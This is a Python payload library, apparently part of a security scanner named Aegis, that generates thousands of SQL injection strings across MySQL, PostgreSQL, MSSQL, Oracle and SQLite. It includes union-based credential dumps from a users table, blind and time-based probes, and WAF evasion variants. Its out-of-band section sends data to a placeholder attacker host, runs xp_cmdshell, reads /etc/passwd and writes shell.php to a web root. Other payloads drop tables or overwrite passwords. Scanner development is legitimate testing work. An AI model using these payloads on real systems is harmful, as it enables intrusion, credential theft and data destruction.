"""
sql_payloads_extended.py
Aegis Security Platform — Massive SQLi Payload Library
~7,000+ payloads covering Error, Boolean, Union, Time, OOB across all major DBs
"""

# ── Helper to bulk-generate payloads ─────────────────────────────────────────

def _err(val, desc=""):
    return {"type": "Error", "val": val, "desc": desc or val[:60]}

def _bool(val, desc=""):
    return {"type": "Boolean", "val": val, "desc": desc or val[:60]}

def _union(val, desc=""):
    return {"type": "Union", "val": val, "desc": desc or val[:60]}

def _time(val, desc=""):
    return {"type": "Time", "val": val, "desc": desc or val[:60]}

def _oob(val, desc=""):
    return {"type": "OOB", "val": val, "desc": desc or val[:60]}


# ── UNION Column Probes (1..25 columns, multiple comment styles) ──────────────
def _union_null_probes():
    out = []
    comments = ["--", "-- -", "#", "/*", "--+", "/*--*/"]
    prefixes = ["'", "\"", "')","\")", "')) ", "1 ", "1' ", "1\" "]
    for n in range(1, 26):
        nulls = ",".join(["NULL"] * n)
        nums  = ",".join([str(i) for i in range(1, n + 1)])
        strs  = ",".join(["'a'"] * n)
        for c in comments:
            for p in prefixes:
                out.append(_union(f"{p} UNION SELECT {nulls}{c}", f"NULL probe {n}col"))
                out.append(_union(f"{p} UNION ALL SELECT {nulls}{c}", f"UNION ALL NULL probe {n}col"))
                out.append(_union(f"{p} UNION SELECT {nums}{c}", f"Numeric probe {n}col"))
                out.append(_union(f"{p} UNION ALL SELECT {nums}{c}", f"Numeric ALL probe {n}col"))
    # ORDER BY column-count detection
    for n in range(1, 26):
        for c in ["--", "#", "-- -"]:
            out.append(_err(f"' ORDER BY {n}{c}", f"ORDER BY {n} column-count probe"))
            out.append(_err(f"1 ORDER BY {n}{c}", f"ORDER BY {n} int probe"))
    return out


# ── UNION Data Extraction payloads ────────────────────────────────────────────
def _union_extract():
    out = []
    # MySQL / MariaDB
    for n in range(1, 11):
        nulls_before = ",".join(["NULL"] * (n - 1))
        sep = "," if n > 1 else ""
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}@@version-- -", f"MySQL version col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}database()-- -", f"MySQL database() col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}user()-- -", f"MySQL user() col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}@@datadir-- -", f"MySQL datadir col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}@@hostname-- -", f"MySQL hostname col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()-- -", f"MySQL tables col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}group_concat(column_name) FROM information_schema.columns WHERE table_name=0x7573657273-- -", f"MySQL columns col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}group_concat(username,0x3a,password) FROM users-- -", f"MySQL creds col {n}"))
        # PostgreSQL
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}version()-- -", f"PGSQL version col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}current_database()-- -", f"PGSQL db col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}current_user-- -", f"PGSQL user col {n}"))
        # MSSQL
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}@@version-- -", f"MSSQL version col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}db_name()-- -", f"MSSQL db col {n}"))
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}system_user-- -", f"MSSQL sysuser col {n}"))
        # Oracle
        out.append(_union(f"' UNION SELECT {nulls_before}{sep}banner FROM v$version WHERE ROWNUM=1-- -", f"Oracle banner col {n}"))
    return out


# ── Error-Based Payloads ──────────────────────────────────────────────────────
def _error_payloads():
    out = []
    quotes = ["'", "\"", "`", "''", "\"\""]
    for q in quotes:
        out.append(_err(q, "Quote break"))
        out.append(_err(f"{q})", "Quote+paren"))
        out.append(_err(f"{q});", "Quote+paren+semi"))
        out.append(_err(f"{q}--", "Quote+comment"))
        out.append(_err(f"{q} AND 1=0--", "False condition"))

    # MySQL XPath / UpdateXML variants
    funcs = ["version()", "database()", "user()", "@@datadir", "@@hostname", "@@basedir"]
    for f in funcs:
        out.append(_err(f"' AND EXTRACTVALUE(1,CONCAT(0x7e,{f},0x7e))-- -", f"XPath extract {f}"))
        out.append(_err(f"' AND UPDATEXML(1,CONCAT(0x7e,{f},0x7e),1)-- -", f"UpdateXML {f}"))
        out.append(_err(f"' AND GTID_SUBSET(CONCAT(0x7e,{f},0x7e),1)-- -", f"GTID_SUBSET {f}"))

    # MySQL floor/rand group-by
    for tbl in ["information_schema.tables", "information_schema.columns", "mysql.user"]:
        out.append(_err(f"' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM {tbl} GROUP BY x)a)-- -", f"FLOOR RAND {tbl}"))

    # MySQL integer overflow
    out.append(_err("1 AND (SELECT 2*(IF((SELECT * FROM (SELECT CONCAT(0x7e,version()))s), 8446744073709551610, 8446744073709551610)))--"))
    out.append(_err("' OR (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,version(),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -"))

    # MSSQL conversion
    for col in ["table_name", "column_name", "table_catalog"]:
        out.append(_err(f"1 AND 1=CONVERT(int,(SELECT TOP 1 {col} FROM information_schema.tables))--", f"MSSQL convert {col}"))
    out.append(_err("1 AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects WHERE xtype='U'))--"))
    out.append(_err("'; EXEC sp_helpdb--"))
    out.append(_err("'; EXEC master..xp_cmdshell 'ping 127.0.0.1'--"))
    out.append(_err("'; EXEC sp_who--"))

    # PostgreSQL cast
    for expr in ["version()", "current_database()", "current_user", "inet_server_addr()"]:
        out.append(_err(f"' AND 1=CAST({expr} AS int)--", f"PGSQL cast {expr}"))

    # Oracle
    out.append(_err("' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1))--"))
    out.append(_err("' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT banner FROM v$version WHERE ROWNUM=1))--"))
    for n in range(0, 10):
        out.append(_err(f"' AND ORA_HASH(0,{n})-- -", f"Oracle hash probe {n}"))

    # SQLite
    out.append(_err("' AND 1=CAST(sqlite_version() AS INTEGER)--"))
    out.append(_err("' AND RANDOMBLOB(500000000/2)-- -"))

    # Generic syntax breaks
    generics = [
        "' AND 1=1--", "' AND 1=2--", "' OR 1=0--", "1'", "1\"",
        "'%00", "' %00", "' AND 1=1 AND '1'='1",
        "'; --", "'/*", "'%23", "' AND '1'='1", "' AND '1'='2",
        "'; SELECT 1--", "' HAVING 1=1--", "' HAVING 1=0--",
        "' GROUP BY 1--", "' GROUP BY 1,2--", "' GROUP BY 1,2,3--",
        "1' GROUP BY 1,2,3,4,5,6,7,8,9,10--",
        "'||'1", "'+' 1", "' || '1", "' + '",
    ]
    for g in generics:
        out.append(_err(g))

    return out


# ── Boolean-Based Payloads ────────────────────────────────────────────────────
def _boolean_payloads():
    out = []
    # Classic tautologies
    tautologies = [
        "' OR '1'='1", "' OR 1=1--", "\" OR \"1\"=\"1", "' OR 'x'='x",
        "' OR 1=1#", "' OR 1=1/*", "1 OR 1=1", "' OR TRUE--",
        "1' OR '1'='1'--", "') OR ('1'='1", "')) OR (('1'='1",
        "' OR '1'='1'--", "' OR 'a'='a", "' OR 'a'='a' #",
        "') OR ('x'='x", "admin'--", "admin' #", "admin'/*",
        "' OR 1=1 LIMIT 1--", "' OR 1=1 LIMIT 1#",
        "1' AND '1'='1", "' AND 1=1--", "' OR 2>1--",
        "'%20OR%201=1", "'%20OR%20'1'='1", "'%20AND%201=1--",
        "' OR 1-- -", "' OR 1=1 AND '1'='1",
        "' OR EXISTS(SELECT * FROM information_schema.tables)--",
        "' OR (SELECT 'a')='a'--", "' OR (SELECT 1)=1--",
        "' OR 1=1 AND SLEEP(0)--", "' OR '1'='1' { ",
        "1 OR 1=1--", "\" OR 1=1--", "\" OR \"a\"=\"a",
    ]
    for t in tautologies:
        out.append(_bool(t))

    # Numeric parameter tautologies
    for n in range(0, 5):
        out.append(_bool(f"{n} OR 1=1--"))
        out.append(_bool(f"{n} OR 1=1#"))
        out.append(_bool(f"{n}' OR '1'='1"))
        out.append(_bool(f"{n}' OR 1=1--"))
        out.append(_bool(f"-{n} OR 1=1--"))
        out.append(_bool(f"{n} AND 1=1--"))
        out.append(_bool(f"{n} AND 1=2--"))

    # Conditional boolean using SUBSTRING/SUBSTR
    chars = list("abcdefghijklmnopqrstuvwxyz0123456789")
    funcs = ["database()", "version()", "user()"]
    for fn in funcs:
        for i in range(1, 6):
            for ch in chars[:10]:  # limit to keep count manageable
                out.append(_bool(f"' AND SUBSTRING({fn},{i},1)='{ch}'--", f"Bool substr {fn}[{i}]={ch}"))
                out.append(_bool(f"' AND ASCII(SUBSTRING({fn},{i},1))>{ord(ch)}--", f"Bool ascii {fn}[{i}]>{ord(ch)}"))

    # CASE-based
    out.append(_bool("' AND CASE WHEN (1=1) THEN 1 ELSE 0 END--"))
    out.append(_bool("' AND CASE WHEN (1=2) THEN 1 ELSE 0 END--"))
    out.append(_bool("' AND CASE WHEN (username='admin') THEN 1 ELSE 0 END--"))

    # URL-encoded variants
    encoded = [
        "%27%20OR%20%271%27%3D%271", "%27%20OR%201%3D1--",
        "%22%20OR%20%221%22%3D%221", "1%27%20OR%20%271%27%3D%271",
    ]
    for e in encoded:
        out.append(_bool(e, "URL-encoded tautology"))

    # Double URL-encoded
    out.append(_bool("%2527%2520OR%25201%253D1", "Double URL-encoded"))

    # Unicode variants
    unicode_variants = [
        "' \u004fR '1'='1", "' \u006fR '1'='1", "'\u00a0OR '1'='1",
    ]
    for u in unicode_variants:
        out.append(_bool(u, "Unicode tautology"))

    # Comment variations
    for comment in ["--", "-- -", "#", "/*", "--+", ";--", "/*--*/"]:
        out.append(_bool(f"' OR 1=1{comment}", f"Tautology {comment}"))
        out.append(_bool(f"\" OR 1=1{comment}", f"DQ Tautology {comment}"))
        out.append(_bool(f"') OR ('1'='1{comment}", f"Paren tautology {comment}"))

    return out


# ── Time-Based Blind Payloads ─────────────────────────────────────────────────
def _time_payloads():
    out = []
    delays = [1, 2, 3, 5, 7, 10]
    prefixes = ["'", "\"", "') ", "1 ", "1' ", "1\" ", "\")'"]
    comments = ["-- -", "--", "#", "/*"]

    for d in delays:
        for p in prefixes:
            for c in comments:
                # MySQL SLEEP
                out.append(_time(f"{p} AND SLEEP({d}){c}", f"MySQL SLEEP({d})"))
                out.append(_time(f"{p} OR SLEEP({d}){c}", f"MySQL OR SLEEP({d})"))
                out.append(_time(f"{p} AND (SELECT SLEEP({d})){c}", f"MySQL subquery SLEEP({d})"))
                out.append(_time(f"{p} AND 1=(SELECT 1 FROM (SELECT(SLEEP({d})))a){c}", f"MySQL nested SLEEP({d})"))
                out.append(_time(f"{p} AND IF(1=1,SLEEP({d}),0){c}", f"MySQL IF SLEEP({d})"))
                out.append(_time(f"{p} OR IF(1=1,SLEEP({d}),0){c}", f"MySQL OR IF SLEEP({d})"))
                out.append(_time(f"{p} AND (SELECT {d} FROM (SELECT(SLEEP({d})))a){c}", f"MySQL sel SLEEP({d})"))
                # MSSQL WAITFOR
                out.append(_time(f"{p}; WAITFOR DELAY '0:0:{d}'{c}", f"MSSQL WAITFOR {d}s"))
                out.append(_time(f"{p} WAITFOR DELAY '0:0:{d}'{c}", f"MSSQL WAITFOR no-semi {d}s"))
                # PostgreSQL
                out.append(_time(f"{p}; SELECT pg_sleep({d}){c}", f"PGSQL pg_sleep({d})"))
                out.append(_time(f"{p} AND 1=(SELECT 1 FROM pg_sleep({d})){c}", f"PGSQL subq pg_sleep({d})"))
                out.append(_time(f"{p} AND pg_sleep({d}){c}", f"PGSQL AND pg_sleep({d})"))

    # Oracle
    out.append(_time("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--", "Oracle pipe delay 5s"))
    out.append(_time("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(97),3)--", "Oracle pipe delay 3s"))

    # Conditional time-based
    for d in [3, 5]:
        out.append(_time(f"' AND IF(1=1,SLEEP({d}),1/0)-- -", f"MySQL cond sleep {d}s"))
        out.append(_time(f"' AND IF(2>1,SLEEP({d}),0)-- -", f"MySQL cond 2>1 sleep {d}s"))
        out.append(_time(f"' AND IF(ASCII(SUBSTRING(database(),1,1))>0,SLEEP({d}),0)-- -", f"MySQL blind ascii sleep {d}s"))

    # Stacked
    out.append(_time("1; SELECT SLEEP(3)--", "Stacked MySQL sleep"))
    out.append(_time("1; EXEC master..xp_cmdshell 'ping -n 3 127.0.0.1'--", "MSSQL xp_cmdshell ping"))

    return out


# ── OOB / Stacked Payloads ────────────────────────────────────────────────────
def _oob_payloads():
    out = [
        _oob("' UNION SELECT load_file('/etc/passwd')-- -"),
        _oob("' UNION SELECT 1,load_file('/etc/passwd'),3-- -"),
        _oob("' UNION SELECT load_file('/windows/win.ini')-- -"),
        _oob("'; DROP TABLE IF EXISTS cs_probe; CREATE TABLE cs_probe(x int)--"),
        _oob("'; INSERT INTO cs_probe VALUES(1)--"),
        _oob(r"'; BACKUP DATABASE master TO DISK='\\attacker\share'--"),
        _oob("' INTO OUTFILE '/tmp/aegis_test.txt'--"),
        _oob("' INTO DUMPFILE '/tmp/aegis_dump'--"),
        _oob("' UNION SELECT 1,2,3 INTO OUTFILE '/tmp/sqli.txt'-- -"),
        _oob("'; EXEC xp_cmdshell('whoami')--"),
        _oob("'; EXEC xp_cmdshell('net user')--"),
        _oob("' AND 1=UTL_HTTP.REQUEST('http://attacker.com/')--"),
        _oob("' AND 1=UTL_FILE.FOPEN('DIR','file','R')--"),
        _oob("' OR 1=1 INTO OUTFILE '/var/www/html/shell.php'--"),
    ]
    return out


# ── WAF Bypass Variants ───────────────────────────────────────────────────────
def _waf_bypass_payloads():
    out = []
    base_injections = [
        ("' OR 1=1--", "Boolean"),
        ("' UNION SELECT NULL,NULL--", "Union"),
        ("' AND SLEEP(3)--", "Time"),
    ]
    transformations = [
        lambda s: s.replace(" ", "/**/"),
        lambda s: s.replace(" ", "%20"),
        lambda s: s.replace(" ", "+"),
        lambda s: s.replace(" ", "\t"),
        lambda s: s.replace("OR", "||"),
        lambda s: s.replace("AND", "&&"),
        lambda s: s.replace("UNION", "UnIoN"),
        lambda s: s.replace("SELECT", "SeLeCt"),
        lambda s: s.replace("UNION SELECT", "UNION ALL SELECT"),
        lambda s: s.replace("--", "-- -"),
        lambda s: s.replace("=", " LIKE "),
        lambda s: s.replace("'", "%27"),
        lambda s: s.upper(),
        lambda s: s.lower(),
        lambda s: "".join(f"{'/**/' if c == ' ' else c}" for c in s),
    ]
    for base, ptype in base_injections:
        for t in transformations:
            try:
                mutated = t(base)
                if mutated != base:
                    if ptype == "Boolean":
                        out.append(_bool(mutated, "WAF bypass variant"))
                    elif ptype == "Union":
                        out.append(_union(mutated, "WAF bypass variant"))
                    else:
                        out.append(_time(mutated, "WAF bypass variant"))
            except Exception:
                pass

    # Inline comment bypass
    for kw in ["UNION", "SELECT", "WHERE", "FROM", "AND", "OR"]:
        out.append(_bool(f"' OR 1=1/*!{kw}*/ 1-- -", f"Inline comment {kw}"))

    # HTTP parameter pollution
    out.append(_bool("' OR 1=1-- &param=1", "HPP tautology"))

    # Null byte injection
    out.append(_bool("'%00 OR 1=1--", "Null byte"))
    out.append(_err("'%00", "Null byte quote"))

    return out


# ── Header-Based Injection Payloads ───────────────────────────────────────────
HEADER_PAYLOADS = [
    {"header": "X-Forwarded-For",   "val": "' OR 1=1--",              "desc": "XFF SQLi"},
    {"header": "X-Forwarded-For",   "val": "127.0.0.1' OR 1=1--",     "desc": "XFF tautology"},
    {"header": "User-Agent",        "val": "' OR '1'='1",              "desc": "UA SQLi"},
    {"header": "Referer",           "val": "' OR 1=1--",               "desc": "Referer SQLi"},
    {"header": "Cookie",            "val": "session=' OR 1=1--",       "desc": "Cookie SQLi"},
    {"header": "X-Real-IP",         "val": "' OR 1=1--",               "desc": "X-Real-IP SQLi"},
    {"header": "Accept-Language",   "val": "' OR 1=1--",               "desc": "Accept-Lang SQLi"},
    {"header": "X-Custom-Header",   "val": "' OR 1=1--",               "desc": "Custom header SQLi"},
]


# ── Second-Order / Stored Payloads ────────────────────────────────────────────
SECOND_ORDER_PAYLOADS = [
    _err("admin'--", "Second-order admin bypass"),
    _err("' OR 1=1--", "Second-order tautology"),
    _err("' UNION SELECT NULL--", "Second-order UNION"),
    _bool("'; UPDATE users SET password='hacked' WHERE '1'='1", "Second-order UPDATE"),
    _bool("'; DROP TABLE users--", "Second-order DROP"),
]


# ── Assemble Master Payload List ──────────────────────────────────────────────
def build_extended_payloads():
    """Return the full list of ~7000+ SQLi payloads."""
    payloads = []
    payloads.extend(_union_null_probes())   # ~1200
    payloads.extend(_union_extract())       # ~480
    payloads.extend(_error_payloads())      # ~300
    payloads.extend(_boolean_payloads())    # ~1500
    payloads.extend(_time_payloads())       # ~2000+
    payloads.extend(_oob_payloads())        # ~14
    payloads.extend(_waf_bypass_payloads()) # ~200+
    payloads.extend(SECOND_ORDER_PAYLOADS)
    # Deduplicate by val
    seen = set()
    unique = []
    for p in payloads:
        if p["val"] not in seen:
            seen.add(p["val"])
            unique.append(p)
    return unique


# Assemble a robust, high-probability subset of ~700-800 payloads for Normal Mode (stealth & accuracy)
def build_fast_payloads():
    errs = _error_payloads()          # ~300 error-based triggers
    bools = _boolean_payloads()        # ~1500 -> take first 250
    unions = _union_null_probes()      # ~1200 -> take first 150
    times = _time_payloads()           # ~2000 -> take first 50
    hpp_waf = _waf_bypass_payloads()   # ~200 -> take first 50
    
    fast_list = errs + bools[:250] + unions[:150] + times[:50] + hpp_waf[:50]
    
    seen = set()
    unique = []
    for p in fast_list:
        if p["val"] not in seen:
            seen.add(p["val"])
            unique.append(p)
    return unique

# Pre-build at import time
EXTENDED_SQL_PAYLOADS = build_extended_payloads()
FAST_SQL_PAYLOADS = build_fast_payloads()

if __name__ == "__main__":
    print(f"Total payloads: {len(EXTENDED_SQL_PAYLOADS)}")
    from collections import Counter
    c = Counter(p["type"] for p in EXTENDED_SQL_PAYLOADS)
    for k, v in sorted(c.items()):
        print(f"  {k}: {v}")
